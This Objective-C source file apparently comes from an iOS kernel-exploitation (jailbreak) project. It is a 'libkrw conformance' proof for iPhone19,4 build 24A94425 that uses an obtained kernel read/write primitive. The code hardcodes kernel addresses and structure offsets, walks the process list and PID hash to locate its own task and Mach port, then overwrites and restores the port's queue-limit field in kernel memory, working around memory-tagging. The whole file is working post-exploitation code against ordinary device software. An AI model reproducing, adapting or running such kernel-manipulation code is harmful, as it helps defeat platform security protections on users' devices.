#import "libkrw_conformance.h"

#import <mach/mach.h>
#import <mach-o/loader.h>
#import <stdarg.h>
#import <stdint.h>
#import <string.h>
#import <sys/sysctl.h>
#import <unistd.h>

static NSString *const KRWConformanceErrorDomain =
    @"com.0xjohnny.krw.libkrw-conformance";

/*
 * iPhone19,4 / 24A94425 only. These values were recovered from the exact
 * full-fileset IDA database, not carried over from another device or build.
 *
 *   proc_iterate       0xfffffe000b130524 -> allproc
 *   proc_find          0xfffffe000b128bd8 -> p_pid / kernproc
 *   proc/task users    0xfffffe000b168d44 -> embedded task offset
 *   proc_find PID hash 0xfffffe000b128c00 -> 32-bit hash mixer
 *                      0xfffffe000b128c74 -> encoded table descriptor
 *                      0xfffffe000b128ca8 -> p_pid at link-0x40
 *                      0xfffffe000b128cb4 -> proc at link-0xa0
 *   mach_port_get_attributes 0xfffffe000abba0c8, flavor 1
 *       0xfffffe000abba310 -> LDRH W9, [X8,#0x3A] (ip_qlimit)
 *   mach_port_set_attributes 0xfffffe000abba610, flavor 1
 *       passes ipc_port+0x28 to 0xfffffe000aba37e8, whose
 *       0xfffffe000aba3864 -> STRH W19, [X20,#0x12] (same +0x3A field)
 *
 * The H18 max-write carrier also reads target+0x40 at
 * 0xfffffe0008d3fa14.  Targeting the aligned qword at ipc_port+0x38 keeps
 * that side read at ipc_port+0x78, inside the same tagged allocation.
 */
static const uint64_t kDuoAllproc = 0xfffffe000b7cc840ULL;
static const uint64_t kDuoPIDHashDescriptor = 0xfffffe000b883948ULL;

static const uint32_t kDuoProcListNext = 0x0;
static const uint32_t kDuoProcPID = 0x60;
static const uint32_t kDuoProcTask = 0x768;
static const uint32_t kDuoProcPIDHashLink = 0xa0;
static const uint32_t kDuoTaskITKSpace = 0x310;
static const uint32_t kDuoIPCSpaceTable = 0x48;
static const uint32_t kDuoIPCEntryObject = 0x0;
static const uint32_t kDuoIPCEntrySize = 0x18;
static const uint32_t kDuoIPCPortQLimitWord = 0x38;
static const uint32_t kDuoIPCPortQLimitShift = 16;

static const uint64_t kDuoVAMask = 0x3ffffffffffULL;
static const uint64_t kDuoVASign = 0x20000000000ULL;

static void ConformanceLog(krw_log_block_t logger, NSString *format, ...) {
    if (!logger) return;
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    logger(line);
}

static BOOL ConformanceFail(NSError **error, NSInteger code,
                            NSString *message) {
    if (error) {
        *error = [NSError errorWithDomain:KRWConformanceErrorDomain
                                     code:code
                                 userInfo:@{NSLocalizedDescriptionKey: message}];
    }
    return NO;
}

static NSString *SysctlString(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size < 2) return @"";
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) return @"";
    return [NSString stringWithUTF8String:data.bytes] ?: @"";
}

static uint64_t CanonicalizeDuoPointer(uint64_t value) {
    value &= kDuoVAMask;
    if (value & kDuoVASign) value |= ~kDuoVAMask;
    return value;
}

/* MTE changes bits 59:56 without changing the canonical VA in bits 41:0. */
static BOOL IsLogicalDuoKernelPointer(uint64_t value) {
    uint64_t normalized = value | 0x0f00000000000000ULL;
    return value != 0 &&
        (normalized & 0xfffffc0000000000ULL) == 0xfffffc0000000000ULL &&
        (value & kDuoVASign) != 0;
}

/* Preserve the logical MTE tag carried by the kernel pointer. This is valid
 * for the proc/task/IPC pointers used below. Do not use it to follow the
 * PAC-signed IOMachPort object field: that small wrapper was the source of the
 * cross-allocation tag fault which this receive-port proof avoids. */
static uint64_t DuoPointerForAccess(uint64_t raw) {
    if (IsLogicalDuoKernelPointer(raw)) return raw;
    const uint64_t tagMask = 0x0f00000000000000ULL;
    uint64_t canonical = CanonicalizeDuoPointer(raw);
    return (canonical & ~tagMask) | (raw & tagMask);
}

static uint64_t DecodeDuoSMRPointer(uint64_t raw) {
    const uint64_t tagMask = 0x0f00000000000000ULL;
    uint64_t value = raw & kDuoVAMask;
    if ((value & kDuoVASign) == 0) {
        if (!value) return 0;
        value = (value & ~0x3fffULL & ~kDuoVASign) | kDuoVASign;
    } else {
        value &= ~0x1fULL;
    }
    uint64_t canonical = CanonicalizeDuoPointer(value);
    return (canonical & ~tagMask) | (raw & tagMask);
}

static BOOL ReadKernel(uint64_t address, void *value, size_t size,
                       NSError **error, NSString *label) {
    int status = krw_kreadbuf(address, value, size);
    if (status == KRWStatusOK) return YES;
    NSString *detail = krw_last_error();
    return ConformanceFail(error, status,
        [NSString stringWithFormat:@"%@ read at 0x%016llx failed: %@",
            label, address, detail.length ? detail : @"unknown error"]);
}

static BOOL Read64(uint64_t address, uint64_t *value, NSError **error,
                   NSString *label) {
    return ReadKernel(address, value, sizeof(*value), error, label);
}

static BOOL Read32(uint64_t address, uint32_t *value, NSError **error,
                   NSString *label) {
    return ReadKernel(address, value, sizeof(*value), error, label);
}

static BOOL ReadAccessPointer(uint64_t address, uint64_t *value,
                              uint64_t *rawValue, NSError **error,
                              NSString *label) {
    uint64_t raw = 0;
    if (!Read64(address, &raw, error, label)) return NO;
    uint64_t resolved = DuoPointerForAccess(raw);
    if (!IsLogicalDuoKernelPointer(resolved)) {
        return ConformanceFail(error, 20,
            [NSString stringWithFormat:
                @"%@ contained invalid pointer 0x%016llx", label, raw]);
    }
    if (value) *value = resolved;
    if (rawValue) *rawValue = raw;
    return YES;
}

static uint32_t DuoPIDHash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

static BOOL ResolveSelfTaskByPIDHash(uint64_t slide, uint64_t *procOut,
                                     uint64_t *taskOut, NSError **error,
                                     krw_log_block_t logger) {
    uint64_t descriptorAddress = 0;
    if (__builtin_add_overflow(kDuoPIDHashDescriptor, slide,
                               &descriptorAddress)) {
        return ConformanceFail(error, 24,
                               @"PID hash descriptor address overflow");
    }

    uint64_t descriptor = 0;
    if (!Read64(descriptorAddress, &descriptor, error,
                @"PID hash descriptor")) return NO;

    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) {
        return ConformanceFail(error, 25,
            [NSString stringWithFormat:
                @"invalid PID hash shift %u in 0x%016llx",
                shift, descriptor]);
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
        return ConformanceFail(error, 26,
            [NSString stringWithFormat:
                @"invalid PID hash mask 0x%llx", mask]);
    }

    uint64_t table = descriptor | UINT64_C(0x00ff000000000000);
    if (!IsLogicalDuoKernelPointer(table) || (table & 7) != 0) {
        return ConformanceFail(error, 27,
            [NSString stringWithFormat:
                @"invalid PID hash table 0x%016llx", table]);
    }

    uint64_t index = DuoPIDHash((uint32_t)getpid()) & (uint32_t)mask;
    /* kread also touches target+0x28. Avoid the final five table slots so
     * that auxiliary access cannot leave the tagged hash allocation. */
    if (index + 5 > mask) {
        return ConformanceFail(error, 28,
            [NSString stringWithFormat:
                @"PID hash bucket %llu is inside guarded table tail",
                index]);
    }
    uint64_t bucket = 0;
    if (__builtin_add_overflow(table, index * sizeof(uint64_t), &bucket) ||
        !IsLogicalDuoKernelPointer(bucket)) {
        return ConformanceFail(error, 29, @"PID hash bucket overflow");
    }

    uint64_t rawLink = 0;
    if (!Read64(bucket, &rawLink, error, @"PID hash bucket")) return NO;
    uint64_t link = DuoPointerForAccess(rawLink);
    pid_t wanted = getpid();
    for (unsigned chain = 0; chain < 16 && rawLink != 0; ++chain) {
        if (!IsLogicalDuoKernelPointer(link) ||
            (link & 7) != 0 || link < kDuoProcPIDHashLink) {
            return ConformanceFail(error, 30,
                [NSString stringWithFormat:
                    @"invalid PID hash link 0x%016llx", link]);
        }
        uint64_t proc = link - kDuoProcPIDHashLink;
        uint32_t pid = UINT32_MAX;
        if (!Read32(proc + kDuoProcPID, &pid, error,
                    @"PID hash proc.p_pid")) return NO;
        if (pid == (uint32_t)wanted) {
            uint64_t task = proc + kDuoProcTask;
            ConformanceLog(logger,
                @"LIBKRW PIDHASH descriptor=0x%016llx table=0x%016llx bucket=0x%016llx index=%llu chain=%u proc=0x%016llx",
                descriptor, table, bucket, index, chain, proc);
            if (procOut) *procOut = proc;
            if (taskOut) *taskOut = task;
            ConformanceLog(logger,
                @"LIBKRW SELF route=pidhash proc=0x%016llx task=0x%016llx",
                proc, task);
            return YES;
        }
        if (!Read64(link, &rawLink, error,
                    @"PID hash collision link")) return NO;
        link = DuoPointerForAccess(rawLink);
    }
    return ConformanceFail(error, 31,
        [NSString stringWithFormat:@"PID %d absent from computed hash bucket",
                                   wanted]);
}

static BOOL ResolveSelfTaskByAllproc(uint64_t slide, uint64_t *procOut,
                                     uint64_t *taskOut, NSError **error,
                                     krw_log_block_t logger) {
    uint64_t allproc = kDuoAllproc + slide;
    uint64_t proc = 0;
    if (!ReadAccessPointer(allproc, &proc, NULL, error,
                           @"allproc.lh_first")) return NO;

    pid_t wanted = getpid();
    for (unsigned index = 0; index < 64 &&
         IsLogicalDuoKernelPointer(proc); ++index) {
        uint32_t pid = UINT32_MAX;
        if (!Read32(proc + kDuoProcPID, &pid, error, @"proc.p_pid")) {
            return NO;
        }
        ConformanceLog(logger,
            @"LIBKRW PROC_SCAN index=%u pid=%u proc=0x%016llx",
            index, pid, proc);
        if (pid == (uint32_t)wanted) {
            uint64_t task = proc + kDuoProcTask;
            if (procOut) *procOut = proc;
            if (taskOut) *taskOut = task;
            ConformanceLog(logger,
                @"LIBKRW SELF proc=0x%016llx task=0x%016llx",
                proc, task);
            return YES;
        }
        if (!ReadAccessPointer(proc + kDuoProcListNext, &proc, NULL, error,
                               @"proc.p_list.le_next")) return NO;
    }
    return ConformanceFail(error, 21,
        [NSString stringWithFormat:@"PID %d not found near allproc head",
                                   wanted]);
}

static BOOL ResolveSelfTask(uint64_t slide, uint64_t *procOut,
                            uint64_t *taskOut, NSError **error,
                            krw_log_block_t logger) {
    NSError *hashError = nil;
    if (ResolveSelfTaskByPIDHash(slide, procOut, taskOut, &hashError,
                                 logger)) {
        return YES;
    }
    ConformanceLog(logger, @"LIBKRW PIDHASH_FALLBACK reason=%@",
        hashError.localizedDescription ?: @"unknown");
    return ResolveSelfTaskByAllproc(slide, procOut, taskOut, error, logger);
}

static BOOL ResolveIPCPort(uint64_t task, mach_port_t port,
                           uint64_t *ipcPortOut, NSError **error,
                           krw_log_block_t logger) {
    uint64_t space = 0;
    if (!ReadAccessPointer(task + kDuoTaskITKSpace, &space, NULL, error,
                           @"task.itk_space")) return NO;

    uint64_t rawTable = 0;
    if (!Read64(space + kDuoIPCSpaceTable, &rawTable, error,
                @"ipc_space.is_table")) return NO;
    uint64_t table = DecodeDuoSMRPointer(rawTable);
    if (!IsLogicalDuoKernelPointer(table)) {
        return ConformanceFail(error, 22,
            [NSString stringWithFormat:
                @"invalid IPC table 0x%016llx (raw 0x%016llx)",
                table, rawTable]);
    }

    uint64_t index = (uint64_t)port >> 8;
    if (index > (UINT64_MAX - table) / kDuoIPCEntrySize) {
        return ConformanceFail(error, 23, @"IPC entry index overflow");
    }
    uint64_t entry = table + index * kDuoIPCEntrySize;
    uint64_t ipcPort = 0;
    if (!ReadAccessPointer(entry + kDuoIPCEntryObject, &ipcPort, NULL,
                           error, @"ipc_entry.ie_object")) return NO;

    ConformanceLog(logger,
        @"LIBKRW OBJECTS space=0x%016llx table=0x%016llx ipc_port=0x%016llx port_name=0x%x",
        space, table, ipcPort, port);
    if (ipcPortOut) *ipcPortOut = ipcPort;
    return YES;
}

BOOL KRWRunLibKRWConformance(uint64_t kernelBase, uint64_t kernelSlide,
                             krw_write64_block_t write64,
                             krw_log_block_t logger, NSError **error) {
    if (![[SysctlString("hw.machine") lowercaseString]
            isEqualToString:@"iphone19,4"] ||
        ![SysctlString("kern.osversion") isEqualToString:@"24A94425"]) {
        return ConformanceFail(error, 1,
            @"dynamic libkrw proof supports iPhone19,4 / 24A94425 only");
    }

    if (!write64) {
        return ConformanceFail(error, 2,
            @"dynamic libkrw proof requires a direct qword writer");
    }
    ConformanceLog(logger,
        @"LIBKRW PLAN api=kbase,kread,kwrite,kmalloc,kdealloc allocator=mach-receive-port field=ipc_port.ip_qlimit base=0x%016llx",
        kernelBase);

    uint32_t magic = 0;
    if (!Read32(kernelBase, &magic, error, @"kernel Mach-O magic") ||
        magic != MH_MAGIC_64) {
        return ConformanceFail(error, 2,
            [NSString stringWithFormat:
                @"kbase/kread check returned 0x%08x, expected MH_MAGIC_64",
                magic]);
    }
    ConformanceLog(logger,
        @"LIBKRW KBASE_PASS base=0x%016llx magic=0x%08x", kernelBase,
        magic);

    mach_port_t proofPort = MACH_PORT_NULL;
    kern_return_t portResult = mach_port_allocate(
        mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &proofPort);
    if (portResult != KERN_SUCCESS || !MACH_PORT_VALID(proofPort)) {
        return ConformanceFail(error, 3,
            [NSString stringWithFormat:
                @"mach_port_allocate(receive) failed: 0x%x", portResult]);
    }
    mach_port_limits_t limits = {0};
    mach_msg_type_number_t limitsCount = MACH_PORT_LIMITS_INFO_COUNT;
    kern_return_t getResult = mach_port_get_attributes(
        mach_task_self(), proofPort, MACH_PORT_LIMITS_INFO,
        (mach_port_info_t)&limits, &limitsCount);
    if (getResult != KERN_SUCCESS ||
        limitsCount != MACH_PORT_LIMITS_INFO_COUNT) {
        mach_port_destroy(mach_task_self(), proofPort);
        return ConformanceFail(error, 4,
            [NSString stringWithFormat:
                @"Mach port limits query failed: get=0x%x count=%u",
                getResult, limitsCount]);
    }
    const mach_port_msgcount_t baselineQLimit = limits.mpl_qlimit;

    BOOL safeToRelease = YES;
    BOOL success = NO;
    NSError *operationError = nil;
    NSError *writeError = nil;
    NSError *restoreError = nil;
    uint64_t proc = 0;
    uint64_t task = 0;
    uint64_t ipcPort = 0;
    uint64_t baselineWord = 0;
    uint64_t markerWord = 0;
    mach_port_msgcount_t markerQLimit = 0;
    mach_port_msgcount_t observedQLimit = 0;
    mach_port_msgcount_t restoredQLimit = 0;

    if (!ResolveSelfTask(kernelSlide, &proc, &task, &operationError,
                         logger) ||
        !ResolveIPCPort(task, proofPort, &ipcPort, &operationError, logger)) {
        goto cleanup;
    }

    uint8_t tag = (uint8_t)((ipcPort >> 56) & 0xf);
    uint64_t target = ipcPort + kDuoIPCPortQLimitWord;
    if (!Read64(target, &baselineWord, &operationError,
                @"ipc_port qlimit qword")) {
        goto cleanup;
    }
    mach_port_msgcount_t kernelQLimit = (mach_port_msgcount_t)
        ((baselineWord >> kDuoIPCPortQLimitShift) & UINT16_MAX);
    if (kernelQLimit != baselineQLimit) {
        operationError = [NSError errorWithDomain:KRWConformanceErrorDomain
            code:5 userInfo:@{NSLocalizedDescriptionKey:
                [NSString stringWithFormat:
                    @"ipc_port qlimit layout mismatch: kernel=%u api=%u",
                    kernelQLimit, baselineQLimit]}];
        goto cleanup;
    }
    markerQLimit = baselineQLimit == 7 ? 8 : 7;
    markerWord = (baselineWord & ~(UINT64_C(0xffff) <<
                                   kDuoIPCPortQLimitShift)) |
        ((uint64_t)markerQLimit << kDuoIPCPortQLimitShift);
    ConformanceLog(logger,
        @"LIBKRW KMALLOC_PASS object=ipc_port address=0x%016llx field=0x%016llx port_name=0x%x mte_tag=0x%x baseline_word=0x%016llx qlimit=%u",
        ipcPort, target, proofPort, tag, baselineWord, baselineQLimit);

    /* Preserve every neighboring bit in the qword and change only ip_qlimit.
     * The public MIG path independently reads that field back from +0x3a. */
    BOOL writeIssued = write64(target, markerWord, &writeError);
    limits = (mach_port_limits_t){0};
    limitsCount = MACH_PORT_LIMITS_INFO_COUNT;
    getResult = mach_port_get_attributes(
        mach_task_self(), proofPort, MACH_PORT_LIMITS_INFO,
        (mach_port_info_t)&limits, &limitsCount);
    observedQLimit = limits.mpl_qlimit;
    BOOL writeOK = writeIssued && getResult == KERN_SUCCESS &&
        limitsCount == MACH_PORT_LIMITS_INFO_COUNT &&
        observedQLimit == markerQLimit;

    BOOL restoreIssued = write64(target, baselineWord, &restoreError);
    limits = (mach_port_limits_t){0};
    limitsCount = MACH_PORT_LIMITS_INFO_COUNT;
    kern_return_t restoreGetResult = mach_port_get_attributes(
        mach_task_self(), proofPort, MACH_PORT_LIMITS_INFO,
        (mach_port_info_t)&limits, &limitsCount);
    restoredQLimit = limits.mpl_qlimit;
    BOOL restoreOK = restoreIssued && restoreGetResult == KERN_SUCCESS &&
        limitsCount == MACH_PORT_LIMITS_INFO_COUNT &&
        restoredQLimit == baselineQLimit;
    safeToRelease = restoreOK;
    if (!restoreOK) {
        operationError = [NSError errorWithDomain:KRWConformanceErrorDomain
            code:6 userInfo:@{NSLocalizedDescriptionKey:
                [NSString stringWithFormat:
                    @"ipc_port qlimit restore failed: issued=%d get=0x%x value=%u error=%@",
                    restoreIssued, restoreGetResult, restoredQLimit,
                    restoreError.localizedDescription ?: @"none"]}];
        goto cleanup;
    }
    if (!writeOK) {
        operationError = [NSError errorWithDomain:KRWConformanceErrorDomain
            code:7 userInfo:@{NSLocalizedDescriptionKey:
                [NSString stringWithFormat:
                    @"ipc_port qlimit write verification failed: issued=%d get=0x%x value=%u error=%@",
                    writeIssued, getResult, observedQLimit,
                    writeError.localizedDescription ?: @"none"]}];
        goto cleanup;
    }

    ConformanceLog(logger,
        @"LIBKRW KWRITE_PASS address=0x%016llx value=0x%016llx verify=mach_port_get_attributes qlimit=%u restore=exact baseline=0x%016llx baseline_qlimit=%u",
        target, markerWord, markerQLimit, baselineWord, baselineQLimit);
    success = YES;

cleanup:
    if (safeToRelease) {
        kern_return_t destroyResult = mach_port_destroy(mach_task_self(),
                                                        proofPort);
        ConformanceLog(logger,
            @"LIBKRW KDEALLOC_PASS port_status=0x%x", destroyResult);
    } else {
        /* Do not destroy an object whose context restoration was not proven. */
        ConformanceLog(logger,
            @"LIBKRW KDEALLOC_WITHHELD reason=restore-not-proven port=0x%x",
            proofPort);
    }

    if (!success) {
        if (error) *error = operationError ?: [NSError
            errorWithDomain:KRWConformanceErrorDomain code:9
            userInfo:@{NSLocalizedDescriptionKey:
                @"dynamic libkrw conformance failed"}];
        return NO;
    }
    ConformanceLog(logger,
        @"LIBKRW PROOF_PASS allocation=dynamic-ipc-port cleanup=destroyed");
    return YES;
}
